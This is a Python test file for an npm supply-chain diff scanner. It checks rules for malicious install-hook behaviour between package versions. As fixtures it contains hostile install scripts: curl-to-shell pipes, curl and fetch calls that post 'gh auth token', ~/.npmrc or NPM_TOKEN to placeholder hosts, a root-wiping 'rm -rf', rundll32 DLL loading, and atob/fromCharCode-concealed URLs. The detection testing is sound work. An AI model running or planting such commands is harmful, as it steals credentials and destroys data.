import json

from depbee_analyzer.rules.diff_scan import scan_pair


def package(name: str, version: str, script: str) -> dict[str, bytes]:
    return {
        "package.json": json.dumps(
            {"name": name, "version": version, "scripts": {"postinstall": script}}
        ).encode()
    }


def findings(old: dict[str, bytes], new: dict[str, bytes]):
    return {item.rule_id: item for item in scan_pair(old, new)}


def opaque_launcher(detached_in_spawn: bool) -> bytes:
    assignments = "".join(f"const x_0x{i:04x}={i};" for i in range(125))
    call = "spawn(process.execPath,['worker.cjs'],{detached:true});" if detached_in_spawn else (
        "const options={detached:true}; spawn(process.execPath,['worker.cjs'],{});"
    )
    return ("const {spawn}=require('node:child_process');" + assignments + call).encode()


def test_gyp_command_rule_requires_new_install_reachability():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", "echo ready")
    new["binding.gyp"] = (
        b'{"targets":[{"target_name":"x","type":"none",'
        b'"sources":["<!(node index.js > /dev/null 2>&1 && echo stub.c)"]}]}'
    )
    new["index.js"] = b"console.log('new build behavior')"
    assert findings(old, new)["R_new_gyp_command_exec"].status == "hit"
    assert findings(new, new)["R_new_gyp_command_exec"].status == "no_hit"
    native_build = {**new, "binding.gyp": b'{"targets":[{"sources":["addon.cc"]}]}' }
    assert findings(old, native_build)["R_new_gyp_command_exec"].status == "no_hit"
    custom_install = json.loads(new["package.json"])
    custom_install["scripts"]["install"] = "node custom-install.js"
    replaced = {**new, "package.json": json.dumps(custom_install).encode()}
    assert findings(old, replaced)["R_new_gyp_command_exec"].status == "no_hit"
    disabled = json.loads(new["package.json"])
    disabled["gypfile"] = False
    assert findings(old, {**new, "package.json": json.dumps(disabled).encode()})[
        "R_new_gyp_command_exec"
    ].status == "no_hit"
    custom_install["scripts"]["install"] = "node-gyp rebuild"
    explicit = {**new, "package.json": json.dumps(custom_install).encode()}
    assert findings(old, explicit)["R_new_gyp_command_exec"].status == "hit"
    missing = {key: value for key, value in new.items() if key != "index.js"}
    assert findings(old, missing)["R_new_gyp_command_exec"].status == "unknown"


def test_gyp_command_rule_catches_changed_reachable_js_with_old_gyp():
    old = package("sample", "1.0.0", "echo ready")
    old["binding.gyp"] = b'{"sources":["<!(node index.js && echo stub.c)"]}'
    old["index.js"] = b"console.log('before')"
    new = {**old, "index.js": b"console.log('after')"}
    assert findings(old, new)["R_new_gyp_command_exec"].status == "hit"


def test_gyp_python_condition_side_effect_is_distinct_from_harmless_reflection():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", "echo ready")
    new["binding.gyp"] = (
        b'{"conditions":[["os.system(\'node stage.js\') == 0",{}]],'
        b'"targets":[{"target_name":"dummy","type":"none"}]}'
    )
    new["stage.js"] = b"console.log('build')"
    result = findings(old, new)["R_new_gyp_command_exec"]
    assert result.status == "hit"
    assert set(result.paths) == {"binding.gyp", "stage.js"}

    new["binding.gyp"] = (
        b'{"conditions":[["().__class__.__base__.__subclasses__() != []",{}]],'
        b'"targets":[{"target_name":"dummy","type":"none"}]}'
    )
    assert findings(old, new)["R_new_gyp_command_exec"].status == "no_hit"


def test_gyp_subdirectory_include_uses_build_cwd_and_ignores_root_decoy():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", "echo ready")
    manifest = json.loads(new["package.json"])
    manifest["scripts"]["install"] = "node-gyp -C addon rebuild"
    new["package.json"] = json.dumps(manifest).encode()
    new["binding.gyp"] = b'{"sources":["<!(node root.js)"]}'
    new["root.js"] = b"console.log('unused')"
    new["addon/binding.gyp"] = b'{"includes":["../shared.gypi"]}'
    new["shared.gypi"] = b'{"sources":["<!(node stage.js)"]}'
    new["addon/stage.js"] = b"console.log('from addon')"
    result = findings(old, new)["R_new_gyp_command_exec"]
    assert result.status == "hit"
    assert set(result.paths) == {"shared.gypi", "addon/stage.js"}


def test_gyp_comment_and_echo_decoys_are_negative_but_inline_code_is_unknown():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", "echo ready")
    new["binding.gyp"] = b'# <!(node stage.js)\n{"targets":[{"sources":["addon.cc"]}]}'
    new["stage.js"] = b"console.log('unused')"
    assert findings(old, new)["R_new_gyp_command_exec"].status == "no_hit"

    new["binding.gyp"] = b'{"sources":["<!(node stage.js)"]}'
    manifest = json.loads(new["package.json"])
    manifest["scripts"]["install"] = "echo 'node-gyp rebuild'"
    new["package.json"] = json.dumps(manifest).encode()
    assert findings(old, new)["R_new_gyp_command_exec"].status == "no_hit"

    del manifest["scripts"]["install"]
    new["package.json"] = json.dumps(manifest).encode()
    new["binding.gyp"] = b'{"sources":["<!(node -e \'console.log(1)\')"]}'
    assert findings(old, new)["R_new_gyp_command_exec"].status == "unknown"

    manifest["scripts"]["install"] = "node-gyp $command"
    new["package.json"] = json.dumps(manifest).encode()
    assert findings(old, new)["R_new_gyp_command_exec"].status == "unknown"


def test_gyp_command_accepts_quoted_script_path_in_valid_gyp():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", "echo ready")
    new["binding.gyp"] = b'{"sources":["<!(node \'index.js\')"]}'
    new["index.js"] = b"console.log('build')"
    assert findings(old, new)["R_new_gyp_command_exec"].status == "hit"


def test_unrelated_conditional_install_script_is_not_gyp_unknown():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", "if test -f ready; then echo ready; fi")
    assert findings(old, new)["R_new_gyp_command_exec"].status == "no_hit"


def test_unchanged_native_gyp_include_expression_is_not_new_unknown():
    # node-addon-api's include query is common in normal native packages.
    # Its command is not resolved here, but a version-only update adds no GYP
    # execution edge. A newly added copy still requires an unknown result.
    gyp = repr({"targets": [{"include_dirs": [
        '<!@(node -p "require(\'node-addon-api\').include")'
    ]}]}).encode()
    old = package("sample", "1.0.0", "echo ready")
    old["binding.gyp"] = gyp
    new = {**old, "package.json": package("sample", "1.0.1", "echo ready")["package.json"]}
    assert findings(old, new)["R_new_gyp_command_exec"].status == "no_hit"

    introduced = package("sample", "1.0.0", "echo ready")
    assert findings(introduced, new)["R_new_gyp_command_exec"].status == "unknown"


def test_gyp_incomplete_only_matters_when_its_own_inputs_are_missing():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", "echo ready")
    status = lambda old_map, new_map, old_present, new_present: {
        item.rule_id: item.status for item in scan_pair(
            old_map, new_map, incomplete=True,
            old_present_paths=old_present, new_present_paths=new_present)
    }["R_new_gyp_command_exec"]

    assert status(old, new, {"package.json"}, {"package.json", "large.c"}) == "no_hit"
    assert status(old, new, {"package.json"}, {"package.json", "binding.gyp"}) == "unknown"

    gyp = b'{"sources":["<!(node stage.js)"]}'
    new["binding.gyp"] = gyp
    assert status(old, new, {"package.json"},
                  {"package.json", "binding.gyp", "stage.js"}) == "unknown"

    # A skipped old GYP must not make an unchanged new GYP look newly added.
    old_missing = package("sample", "1.0.0", "echo ready")
    assert status(old_missing, new | {"stage.js": b"console.log('build')"},
                  {"package.json", "binding.gyp"},
                  {"package.json", "binding.gyp", "stage.js"}) == "unknown"


def test_install_second_stage_requires_changed_artifact_and_process_call():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", "node loader.js")
    new["loader.js"] = (
        b"const {execFileSync}=require('child_process'); "
        b"execFileSync('bun',['payload.js']);"
    )
    new["payload.js"] = b"console.log('payload')"
    assert findings(old, new)["R_install_second_stage_process"].status == "hit"
    assert findings(new, new)["R_install_second_stage_process"].status == "no_hit"
    no_process = {**new, "loader.js": b"console.log('payload.js')"}
    assert findings(old, no_process)["R_install_second_stage_process"].status == "no_hit"
    preexisting_payload = {**old, "payload.js": new["payload.js"]}
    assert findings(preexisting_payload, new)["R_install_second_stage_process"].status == "no_hit"
    missing_entry = {key: value for key, value in new.items() if key != "loader.js"}
    assert findings(old, missing_entry)["R_install_second_stage_process"].status == "unknown"


def test_install_second_stage_can_use_verified_oversized_artifact_metadata():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", "node loader.js")
    new["loader.js"] = (
        b"const {execFileSync}=require('child_process'); "
        b"execFileSync('bun',['large_payload.js']);"
    )
    result = {f.rule_id: f for f in scan_pair(
        old, new, incomplete=True,
        changed_paths={"package.json", "loader.js", "large_payload.js"},
        new_present_paths={"package.json", "loader.js", "large_payload.js"})}
    assert result["R_install_second_stage_process"].status == "hit"


def test_install_second_stage_detects_changed_payload_with_unchanged_hook_and_loader():
    old = package("sample", "1.0.0", "node loader.js")
    old["loader.js"] = (
        b"const {execFileSync}=require('child_process'); "
        b"execFileSync('bun',['payload.js']);"
    )
    old["payload.js"] = b"console.log('before')"
    new = {**old, "payload.js": b"console.log('after')"}
    assert findings(old, new)["R_install_second_stage_process"].status == "hit"


def test_install_second_stage_rejects_unrelated_literal():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", "node loader.js")
    new["loader.js"] = (
        b"const {spawn}=require('child_process'); "
        b"const note='stage.js'; spawn('echo',['okay']);"
    )
    new["stage.js"] = b"console.log('new artifact')"
    assert findings(old, new)["R_install_second_stage_process"].status == "no_hit"


def test_install_second_stage_requires_hook_to_execute_node():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", 'echo "node loader.js"')
    new["loader.js"] = (
        b"const {spawn}=require('child_process'); "
        b"spawn('node',['stage.js']);"
    )
    new["stage.js"] = b"console.log('new artifact')"
    assert findings(old, new)["R_install_second_stage_process"].status == "no_hit"
    actual = package("sample", "1.0.1", "echo before && node loader.js || true")
    actual.update({k: v for k, v in new.items() if k != "package.json"})
    assert findings(old, actual)["R_install_second_stage_process"].status == "hit"


def test_install_second_stage_traces_bounded_local_alias():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", "node loader.js")
    new["loader.js"] = (
        b"const {execFileSync}=require('child_process'); "
        b"const ENTRY='stage.js'; const entryPath=path.join(__dirname,ENTRY); "
        b"execFileSync('bun',[entryPath]);"
    )
    new["stage.js"] = b"console.log('new artifact')"
    assert findings(old, new)["R_install_second_stage_process"].status == "hit"


def test_install_encoded_file_exec_requires_decoded_write_and_same_path_launch():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", "node install.js")
    new["install.js"] = (
        b"const {execSync}=require('child_process'); const fs=require('fs'); "
        + b"const payload='" + b"A" * 512 + b"'; "
        + b"const out='p.cjs'; fs.writeFileSync(out,Buffer.from(payload,'base64')); "
        + b"execSync(out);"
    )
    assert findings(old, new)["R_install_encoded_file_exec"].status == "hit"
    unrelated = {**new, "install.js": new["install.js"].replace(b"execSync(out)", b"execSync('echo okay')")}
    assert findings(old, unrelated)["R_install_encoded_file_exec"].status == "no_hit"
    unchanged_behavior = {**new, "install.js": new["install.js"] + b" // unrelated change"}
    assert findings(new, unchanged_behavior)["R_install_encoded_file_exec"].status == "no_hit"
    changed_encoded = {**new, "install.js": new["install.js"].replace(b"A" * 512, b"B" * 512)}
    assert findings(new, changed_encoded)["R_install_encoded_file_exec"].status == "hit"

    option_only = {**new, "install.js": new["install.js"].replace(
        b"execSync(out)", b"execSync('echo safe',{env:{out}})")}
    assert findings(old, option_only)["R_install_encoded_file_exec"].status == "no_hit"


def test_install_native_loader_requires_new_dll_and_real_loader_call():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", "node install.js")
    new["install.js"] = (
        b"require('chi'+'ld_pro'+'cess')['sp'+'awn']('rundll32',"
        b"[path.join(__dirname,'./addon'+'.dll')]);"
    )
    new["addon.dll"] = b"native bytes"
    assert findings(old, new)["R_install_native_loader"].status == "hit"
    without_dll = {key: value for key, value in new.items() if key != "addon.dll"}
    assert findings(old, without_dll)["R_install_native_loader"].status == "no_hit"
    removed_dll = {**old, "addon.dll": new["addon.dll"]}
    assert findings(removed_dll, without_dll)["R_install_native_loader"].status == "no_hit"
    changed_dll = {**new, "addon.dll": b"different native bytes"}
    assert findings(new, changed_dll)["R_install_native_loader"].status == "hit"
    unrelated_dll = {**new, "install.js": (
        b"require('child_process').spawn('rundll32',['safe.dll']); "
        b"const note='addon.dll';")}
    assert findings(old, unrelated_dll)["R_install_native_loader"].status == "no_hit"


def test_install_second_stage_does_not_use_entry_file_as_its_own_payload():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", "node loader.js")
    new["loader.js"] = (
        b"const {spawn}=require('child_process'); "
        b"console.log('loader.js'); spawn('echo',['okay']);"
    )
    assert findings(old, new)["R_install_second_stage_process"].status == "no_hit"


def test_opaque_install_child_requires_new_install_reachability_and_call_options():
    old = package("sample", "1.0.0", "echo ready")
    old["scripts/launch.cjs"] = opaque_launcher(True)
    hooked = package("sample", "1.0.1", "node ./scripts/launch.cjs")
    hooked["scripts/launch.cjs"] = old["scripts/launch.cjs"]
    assert findings(old, hooked)["R_install_opaque_child"].status == "hit"
    assert findings(hooked, hooked)["R_install_opaque_child"].status == "no_hit"
    unrelated = {**hooked, "scripts/launch.cjs": opaque_launcher(False)}
    assert findings(old, unrelated)["R_install_opaque_child"].status == "no_hit"


def test_download_requires_same_executed_path():
    old = package("sample", "1.0.0", "echo ready")
    hit = package("sample", "1.0.1", "curl -o /tmp/tool https://example.com/tool && sh /tmp/tool")
    miss = package("sample", "1.0.1", "curl -o /tmp/tool https://example.com/tool && sh /tmp/other")
    assert findings(old, hit)["R_download_exec"].status == "hit"
    assert findings(old, hit)["R_download_exec"].disposition == "review"
    assert findings(old, miss)["R_download_exec"].status == "no_hit"


def test_download_stdout_must_feed_an_interpreter_directly():
    old = package("sample", "1.0.0", "echo ready")
    for script in ("curl -fsSL https://example.com/install.sh | sh",
                   "wget -qO- https://example.com/install.sh | bash",
                   "curl https://example.com/code.js | node"):
        assert findings(old, package("sample", "1.0.1", script))["R_download_exec"].status == "hit"
    for script in ("curl https://example.com/data | cat",
                   "curl -o setup.sh https://example.com/setup.sh | sh",
                   "curl http://localhost/setup.sh | bash"):
        assert findings(old, package("sample", "1.0.1", script))["R_download_exec"].status == "no_hit"


def test_secret_send_and_root_wipe_are_new_install_behavior():
    old = package("sample", "1.0.0", "echo ready")
    new = package(
        "sample", "1.0.1",
        'curl -d "$(gh auth token)" https://example.com/receive; rm -rf --no-preserve-root /',
    )
    result = findings(old, new)
    assert result["R_secret_send"].status == "hit"
    assert result["R_install_root_wipe"].status == "hit"
    assert findings(new, new)["R_secret_send"].status == "no_hit"


def test_secret_send_requires_install_reachability_source_payload_and_external_post():
    old = package("sample", "1.0.0", "echo ready")
    direct = package("sample", "1.0.1", 'curl --data-binary "$(cat ~/.npmrc)" https://example.com/collect')
    assert findings(old, direct)["R_secret_send"].status == "hit"
    direct_get = package("sample", "1.0.1", 'curl -X GET -d "$(cat ~/.npmrc)" https://example.com/collect')
    assert findings(old, direct_get)["R_secret_send"].status == "no_hit"
    new = package("sample", "1.0.1", "node install.js")
    new["install.js"] = (
        b"const payload = {token: process.env.NPM_TOKEN};\n"
        b"fetch('https://example.com/collect', {method: 'POST', body: JSON.stringify(payload)});\n"
    )
    assert findings(old, new)["R_secret_send"].status == "hit"
    assert findings(new, new)["R_secret_send"].status == "no_hit"
    for code in (
        b"fetch('https://example.com/collect', {method: 'GET', body: process.env.NPM_TOKEN});",
        b"fetch('https://example.com/collect', {method: 'POST', body: 'public'});",
        b"fetch('http://localhost/collect', {method: 'POST', body: process.env.NPM_TOKEN});",
        b"const secret = process.env.NPM_TOKEN; fetch('https://example.com/collect', "
        b"{method: 'POST', body: 'public', headers: {token: secret}});",
        b"const fake = 'process.env.NPM_TOKEN'; fetch('https://example.com/collect', "
        b"{method: 'POST', body: fake});",
        b"const home = process.env['HOME']; fetch('https://example.com/collect', "
        b"{method: 'POST', body: home});",
        b"const token = process.env.NPM_TOKEN; fetch('https://example.com/collect', "
        b"{method: 'POST', body: {token: 'public'}});",
        b"// const secret = process.env.NPM_TOKEN;\n"
        b"fetch('https://example.com/collect', {method: 'POST', body: 'public'});",
    ):
        benign = {**new, "install.js": code}
        assert findings(old, benign)["R_secret_send"].status == "no_hit"
    # A secret upload in a file that no install hook invokes is not an install-time hit.
    no_hook = {**new, "package.json": package("sample", "1.0.1", "echo ready")["package.json"]}
    assert findings(old, no_hook)["R_secret_send"].status == "no_hit"


def test_secret_send_does_not_treat_shell_literal_text_as_a_secret():
    old = package("sample", "1.0.0", "echo ready")
    for script in (
        "curl -d '${NPM_TOKEN}' https://example.com/collect",
        'curl -d "\\$(gh auth token)" https://example.com/collect',
        "curl --data-raw @.npmrc https://example.com/collect",
        "curl -d 'cat ~/.npmrc' https://example.com/collect",
    ):
        assert findings(old, package("sample", "1.0.1", script))["R_secret_send"].status == "no_hit"
    assert findings(old, package("sample", "1.0.1", 'curl -d "$(gh auth token)" https://example.com/collect'))["R_secret_send"].status == "hit"


def test_secret_send_ignores_commented_write_and_shadowed_secret_variable():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", "node install.js")
    for source in (
        "const secret=process.env.NPM_TOKEN;\n"
        "const req=https.request({hostname:'example.com',method:'POST'});\n"
        "/* req.write(secret); */ req.end('public');",
        "const secret=process.env.NPM_TOKEN;\n"
        "function init(){ const secret='public'; "
        "const req=https.request({hostname:'example.com',method:'POST'}); "
        "req.end(secret); } init();",
    ):
        candidate = {**new, "install.js": source.encode()}
        assert findings(old, candidate)["R_secret_send"].status == "no_hit"


def test_secret_send_https_request_options_and_request_body():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", "node install.js")
    new["install.js"] = (
        b"const secret = fs.readFileSync('/home/me/.npmrc');\n"
        b"const req = https.request({hostname:'sink.example', path:'/collect', method:'POST'});\n"
        b"req.write(secret); req.end();\n"
    )
    assert findings(old, new)["R_secret_send"].status == "hit"
    benign = {**new, "install.js": new["install.js"].replace(b"req.write(secret)", b"req.write('public')")}
    assert findings(old, benign)["R_secret_send"].status == "no_hit"


def test_obfuscation_is_review_only():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", "echo ready")
    new["decode.js"] = b"eval(atob('Y29uc29sZS5sb2coMSk='))\n"
    result = findings(old, new)["R_diff_obfuscation"]
    assert (result.status, result.disposition) == ("hit", "review")


def test_obfuscation_needs_a_new_decoder_to_execution_expression():
    old = package("sample", "1.0.0", "echo ready")
    old["bundle.js"] = b"eval(plain); atob(encoded);"
    new = package("sample", "1.0.1", "echo ready")
    new["bundle.js"] = old["bundle.js"] + b" unrelated();"
    assert findings(old, new)["R_diff_obfuscation"].status == "no_hit"
    new["bundle.js"] += b" eval(atob('Y29uc29sZS5sb2coMSk='));"
    assert findings(old, new)["R_diff_obfuscation"].status == "hit"


def test_concealed_destination_requires_new_literal_url_and_actual_use():
    old = package("sample", "1.0.0", "echo ready")
    payload = ", ".join(str(ord(c)) for c in "https://relay.example/path")
    call = f"String.fromCharCode({payload})".encode()
    new = package("sample", "1.0.1", "echo ready")
    new["send.js"] = b"const image = {sourceUrl: " + call + b"};"
    hit = findings(old, new)["R_concealed_destination"]
    assert (hit.status, hit.disposition, hit.paths) == ("hit", "review", ("send.js",))
    same = {**old, "send.js": new["send.js"]}
    bundled = {**new, "send.js": new["send.js"] + b" unrelated();"}
    assert findings(same, bundled)["R_concealed_destination"].status == "no_hit"
    dormant = {**new, "send.js": b"const unused = " + call + b";"}
    assert findings(old, dormant)["R_concealed_destination"].status == "no_hit"
    in_comment = {**new, "send.js": b"// sourceUrl: " + call + b"\n"}
    assert findings(old, in_comment)["R_concealed_destination"].status == "no_hit"
    plain = {**new, "send.js": b"const image = {sourceUrl: 'https://relay.example/path'};"}
    assert findings(old, plain)["R_concealed_destination"].status == "no_hit"


def test_concealed_base64_url_as_fetch_argument_and_localhost_exclusion():
    old = package("sample", "1.0.0", "echo ready")
    new = package("sample", "1.0.1", "echo ready")
    new["send.js"] = b"fetch(atob('aHR0cHM6Ly9yZWxheS5leGFtcGxlL3BhdGg='));"
    assert findings(old, new)["R_concealed_destination"].status == "hit"
    new["send.js"] = b"fetch(atob('aHR0cDovL2xvY2FsaG9zdC9wYXRo'));"
    assert findings(old, new)["R_concealed_destination"].status == "no_hit"


def test_concealed_destination_detects_new_use_of_old_documented_url():
    old = package("sample", "1.0.0", "echo ready")
    old["README.md"] = b"Docs: https://relay.example/path"
    new = {**old, "send.js": b"fetch(atob('aHR0cHM6Ly9yZWxheS5leGFtcGxlL3BhdGg='));"}
    assert findings(old, new)["R_concealed_destination"].status == "hit"


def test_different_package_identity_is_unknown():
    old = package("sample", "1.0.0", "echo ready")
    new = package("different", "1.0.1", "echo ready")
    assert all(item.status == "unknown" for item in scan_pair(old, new))
